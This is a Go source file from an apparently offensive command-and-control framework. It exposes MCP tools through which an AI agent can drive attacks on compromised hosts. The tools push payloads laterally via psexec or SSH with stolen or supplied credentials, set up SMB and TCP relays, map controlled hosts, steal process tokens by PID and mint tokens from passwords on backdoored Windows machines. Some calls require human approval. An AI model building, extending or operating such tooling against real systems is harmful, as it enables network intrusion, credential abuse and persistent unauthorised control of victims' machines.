package api

import (
	"context"

	"xuantong/internal/master/mcp"
	"xuantong/internal/master/registry"
	"xuantong/sdk/workersdk"
)

// lateralMcpTools 返回横向链路类 MCP 工具。
//
// 链路台账在监听器节点本地；master 只做编排。工具参数与返回均不含 link_key/
// relay_key，create 只回 object key 与 sha256。
func (h *Handler) lateralMcpTools() []*mcp.Op {
	return []*mcp.Op{
		{
			ID: "host.lateral.list", Title: "列出横向链路",
			Description: "列出监听器节点上的横向链路：父级/子级主机、传输、方向、地址、状态、深度与产物元数据。只读操作，不返回任何密钥。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"worker":         strProp("监听器节点名（可空，聚合全部）"),
				"parent_host_id": strProp("父级主机标识（可空）"),
				"state":          strProp("链路状态（pending/active/offline/closed/expired/orphaned，可空）"),
			}),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.LateralList, "/api/v1/c2/lateral/list", nil, map[string]interface{}{
					"worker":         argString(args, "worker"),
					"parent_host_id": argString(args, "parent_host_id"),
					"state":          argString(args, "state"),
				})
			},
		},
		{
			ID: "host.lateral.create", Title: "创建横向链路",
			Description: "在在线父级上创建一条横向链路：节点编译叶子载荷并推文件节点，返回 object key/sha256 与父级/叶子地址。需要人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"parent_host_id": strProp("在线父级主机标识"),
				"transport":      strProp("传输：smb / tcp"),
				"direction":      strProp("方向：bind / reverse"),
				"target_host":    strProp("目标 IP/主机名"),
				"pipe_name":      strProp("SMB 管道名（transport=smb 时必填）"),
				"port":           intProp("TCP 端口（transport=tcp 时必填）"),
				"os":             strProp("叶子目标系统：windows / linux"),
				"arch":           strProp("叶子目标架构：amd64 / arm64 / 386 / arm"),
				"fileworker":     strProp("叶子载荷落点文件节点（可空，取最早添加的节点）"),
				"remark":         strProp("备注（可空）"),
			}, "parent_host_id", "transport", "direction", "target_host"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.LateralCreate, "/api/v1/c2/lateral/create", nil, map[string]interface{}{
					"parent_host_id": argString(args, "parent_host_id"),
					"transport":      argString(args, "transport"),
					"direction":      argString(args, "direction"),
					"target_host":    argString(args, "target_host"),
					"pipe_name":      argString(args, "pipe_name"),
					"port":           argInt(args, "port"),
					"os":             argString(args, "os"),
					"arch":           argString(args, "arch"),
					"fileworker":     argString(args, "fileworker"),
					"remark":         argString(args, "remark"),
				})
			},
		},
		{
			ID: "host.lateral.start", Title: "启动横向链路",
			Description: "取链路 0xB6 任务内容并下发父级。内容含 relay_key，不返回给调用方；重复调用在链路已连接时会失败。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"link_id":        strProp("链路标识"),
				"parent_host_id": strProp("父级主机标识"),
				"worker":         strProp("监听器节点名（可空，由父级归属解析）"),
			}, "link_id", "parent_host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.LateralStart, "/api/v1/c2/lateral/start", nil, map[string]interface{}{
					"link_id":        argString(args, "link_id"),
					"parent_host_id": argString(args, "parent_host_id"),
					"worker":         argString(args, "worker"),
				})
			},
		},
		{
			ID: "host.lateral.close", Title: "关闭横向链路",
			Description: "撤销链路：节点关闭中继与链路会话，并尽力下发 0xB7 停止父级中继。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"link_id":        strProp("链路标识"),
				"parent_host_id": strProp("父级主机标识"),
				"worker":         strProp("监听器节点名（可空）"),
			}, "link_id", "parent_host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.LateralClose, "/api/v1/c2/lateral/close", nil, map[string]interface{}{
					"link_id":        argString(args, "link_id"),
					"parent_host_id": argString(args, "parent_host_id"),
					"worker":         argString(args, "worker"),
				})
			},
		},
		{
			ID: "host.lateral.remove", Title: "删除横向链路",
			Description: "删除一条已关闭或已过期的链路记录。不可恢复，MCP 调用需人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"link_id":        strProp("链路标识"),
				"parent_host_id": strProp("父级主机标识"),
				"worker":         strProp("监听器节点名（可空）"),
			}, "link_id", "parent_host_id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.LateralRemove, "/api/v1/c2/lateral/remove", nil, map[string]interface{}{
					"link_id":        argString(args, "link_id"),
					"parent_host_id": argString(args, "parent_host_id"),
					"worker":         argString(args, "worker"),
				})
			},
		},
		{
			ID: "host.lateral.exec", Title: "一键横向投递",
			Description: "创建链路并自动投递叶子载荷到目标执行（psexec=Windows/ADMIN$+服务，ssh=Linux/SSH），成功后可自动下发 0xB6 启动链路。受理即返回，终态见执行日志。凭据即用即弃或引用凭据本，任何位置不回显。需要人工审批。",
			Category:    "主机管理", Risk: workersdk.RiskDangerous, PermKey: PermHostDanger,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"parent_host_id": strProp("在线父级主机标识"),
				"technique":      strProp("投递技术：psexec / ssh"),
				"transport":      strProp("传输：psexec 配 smb、ssh 配 tcp"),
				"direction":      strProp("方向：bind / reverse"),
				"target_host":    strProp("目标 IP/主机名"),
				"pipe_name":      strProp("SMB 管道名（transport=smb 时必填）"),
				"port":           intProp("TCP 端口（transport=tcp 时必填）"),
				"os":             strProp("叶子目标系统"),
				"arch":           strProp("叶子目标架构（可空，取父级）"),
				"fileworker":     strProp("文件节点（可空，取最早添加的节点）"),
				"cred_kind":      strProp("凭据形态：pw（用户名口令）/ token（当前模拟令牌）"),
				"username":       strProp("凭据用户名（cred_kind=pw 时）"),
				"password":       strProp("凭据口令（即用即弃，日志掩码）"),
				"cred_ref":       strProp("凭据本记录 id（与 username/password 二选一）"),
				"remote_name":    strProp("目标侧文件/服务名（可空，自动随机）"),
				"cleanup":        strProp("清理策略：full（缺省）/ service / none"),
				"auto_start":     boolProp("投递成功后自动下发 0xB6（缺省 true）"),
				"ssh_port":       intProp("ssh 端口（可空，缺省 22）"),
				"remark":         strProp("备注（可空）"),
			}, "parent_host_id", "technique", "transport", "direction", "target_host", "cred_kind"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.LateralExec, "/api/v1/c2/lateral/exec", nil, map[string]interface{}{
					"parent_host_id": argString(args, "parent_host_id"),
					"technique":      argString(args, "technique"),
					"transport":      argString(args, "transport"),
					"direction":      argString(args, "direction"),
					"target_host":    argString(args, "target_host"),
					"pipe_name":      argString(args, "pipe_name"),
					"port":           argInt(args, "port"),
					"os":             argString(args, "os"),
					"arch":           argString(args, "arch"),
					"fileworker":     argString(args, "fileworker"),
					"credential": map[string]interface{}{
						"kind": argString(args, "cred_kind"), "username": argString(args, "username"),
						"password": argString(args, "password"), "cred_ref": argString(args, "cred_ref"),
					},
					"remote_name": argString(args, "remote_name"),
					"cleanup":     argString(args, "cleanup"),
					"auto_start":  argBool(args, "auto_start"),
					"ssh_port":    argInt(args, "ssh_port"),
					"remark":      argString(args, "remark"),
				})
			},
		},
		{
			ID: "host.topology", Title: "查看网络拓扑",
			Description: "聚合受控主机、横向链路与一键投递的终态，返回拓扑节点与边（主机标识、地址、系统、在线状态、链路传输/方向/技术/状态、投递终态）。只读操作，不返回任何密钥；调用按既有口径写 mcp_tool_call 审计（内容不含密钥）。",
			Category:    "主机管理", Risk: workersdk.RiskSafe, PermKey: PermHostView,
			RequiredKinds: []string{registry.KindListener},
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"worker": strProp("监听器节点名（可空，聚合全部）"),
			}),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.TopologyGraph, "/api/v1/c2/topology/graph", nil, map[string]interface{}{
					"worker": argString(args, "worker"),
				})
			},
		},
	}
}

// tokenMcpTools 返回令牌操纵类 MCP 工具（0xB9，仅 Windows 父级）。
//
// 口令参数在审批快照与日志里按凭据类字段掩码；审计只记用户名/PID。
func (h *Handler) tokenMcpTools() []*mcp.Op {
	return []*mcp.Op{
		{
			ID: "host.token.steal", Title: "窃取进程令牌",
			Description: "从指定 PID 窃取令牌并模拟（替换单一活跃模拟槽），配合 host.lateral.exec 的 token 凭据形态使用。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"id":  strProp("Windows 主机标识"),
				"pid": intProp("目标进程 PID"),
			}, "id", "pid"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.TokenSteal, "/api/v1/c2/token/steal", nil, map[string]interface{}{
					"id": argString(args, "id"), "pid": argInt(args, "pid"),
				})
			},
		},
		{
			ID: "host.token.make", Title: "铸造网络凭据令牌",
			Description: "用用户名/口令铸造令牌并模拟（缺省 netonly：仅网络凭据，本地身份不变），供横向投递以该身份认证。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"id":         strProp("Windows 主机标识"),
				"username":   strProp("用户名（DOMAIN\\user 或 UPN）"),
				"password":   strProp("口令（日志掩码）"),
				"logon_type": strProp("登录类型：netonly（缺省）/ interactive"),
			}, "id", "username", "password"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.TokenMake, "/api/v1/c2/token/make", nil, map[string]interface{}{
					"id": argString(args, "id"), "username": argString(args, "username"),
					"password": argString(args, "password"), "logon_type": argString(args, "logon_type"),
				})
			},
		},
		{
			ID: "host.token.revert", Title: "恢复进程身份",
			Description: "清除当前模拟，恢复后门进程自身身份。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"id": strProp("Windows 主机标识"),
			}, "id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.TokenRevert, "/api/v1/c2/token/revert", nil, map[string]interface{}{
					"id": argString(args, "id"),
				})
			},
		},
		{
			ID: "host.token.status", Title: "查询当前身份",
			Description: "回报后门当前的有效身份（无模拟时为进程自身）。",
			Category:    "主机管理", Risk: workersdk.RiskNormal, PermKey: PermHostOp,
			Params: paramSchema(map[string]workersdk.CapabilityParamProperty{
				"id": strProp("Windows 主机标识"),
			}, "id"),
			Executor: func(ctx context.Context, caller mcp.Caller, args mcp.Args) (map[string]interface{}, error) {
				return h.callInternal(caller, h.TokenStatus, "/api/v1/c2/token/status", nil, map[string]interface{}{
					"id": argString(args, "id"),
				})
			},
		},
	}
}
